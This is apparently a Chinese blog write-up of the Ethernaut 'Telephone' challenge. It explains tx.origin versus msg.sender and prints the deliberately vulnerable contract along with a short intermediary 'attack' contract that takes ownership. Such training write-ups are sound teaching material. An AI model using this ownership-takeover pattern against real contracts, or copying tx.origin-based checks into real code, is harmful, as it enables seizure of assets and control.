---
title: "Ethernaut 04 · Telephone"
status: "published"
publishedAt: "2022-11-15T12:00:00+08:00"
summary: "比较交易发起者与直接调用者这两种身份。"
category: "Ethernaut"
seriesOrder: 4
tags: ["Ethernaut", "合约安全", "调用者身份", "权限管理"]
---

![文章封面](./images/photo-41004c780ac9.webp)

这个题还是比较简单，主要就是搞清楚tx.origin和msg.sender的区别

- tx.origin 读取交易启动的原始地址
- msg.sender: 读取调用交易的上层地址

简单的举个例子 ：我通过合约A来调用合约B，那么对B来说，msg.sender的为合约A的地址，tx.origin为我的地址

所以，要解决这个问题：我们不能直接调用这个合约的changOwner()方法，应该写一个中间合约来调用这个方法

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract Telephone {

  address public owner;

  constructor() {
    owner = msg.sender;
  }

  function changeOwner(address _owner) public {
    if (tx.origin != msg.sender) {
      owner = _owner;
    }
  }
}

contract attack{
    Telephone telephone = Telephone(0xd76a30ec4e2aFdeEaBE663a2cAE3449DB22C50F5);
    function attack1(address _myaddress)  public{
         telephone.changeOwner(_myaddress);
    }

}
```

![Ethernaut 04 · Telephone · 图 1](./images/figure-01.png)

![Ethernaut 04 · Telephone · 图 2](./images/figure-02.png)
